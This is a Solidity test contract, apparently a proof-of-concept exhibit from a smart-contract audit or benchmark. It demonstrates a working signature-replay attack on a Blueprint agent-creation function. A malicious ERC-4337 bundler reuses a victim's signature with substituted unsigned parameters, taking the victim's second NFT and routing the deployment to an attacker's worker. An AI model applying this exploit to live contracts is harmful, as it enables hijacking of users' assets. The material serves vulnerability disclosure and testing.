// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L04_r1 is ExhibitHarness {
    MockERC721 nft;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        // victim (signer 0xA11CE) owns two NFT tokens
        nft.mint(vm.addr(0xA11CE), 1);
        nft.mint(vm.addr(0xA11CE), 2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);
        _setup();

        address victim = vm.addr(0xA11CE);
        address attacker = makeAddr("bundler");
        address attackerWorker = makeAddr("attackerWorker");
        _attacker(attacker);
        _victim(victim);

        bytes32 pid = bytes32(0x1111);
        string memory proposal = "prop";
        string memory url = "https://app.crestal.network";

        // Victim signs intent: create agent with tokenId 1 and NO private worker
        (bytes memory sig, ) = generateSignature(pid, proposal, url);

        // Attacker (malicious bundler) replays the same signature from the
        // ERC-4337 mempool but substitutes unsigned parameters:
        // tokenId 2 and privateWorkerAddress = attackerWorker.
        vm.startPrank(attacker);
        bytes32 reqID = blueprint.createAgentWithSigWithNFT(
            pid, proposal, attackerWorker, url, sig, 2
        );
        vm.stopPrank();

        // The substituted call succeeded: deployment is assigned to the attacker's worker
        (BlueprintCore.Status st, address w) = blueprint.requestDeploymentStatus(reqID);
        assertTrue(w == attackerWorker, "substitution failed: worker not attacker");
        assertTrue(st == BlueprintCore.Status.Pickup, "substitution failed: status");

        // Victim's original intended operation now reverts (projectId consumed)
        vm.prank(victim);
        try blueprint.createAgentWithSigWithNFT(pid, proposal, dummyAddress, url, sig, 1) {
            fail("victim original op should have reverted");
        } catch {}
    }
}
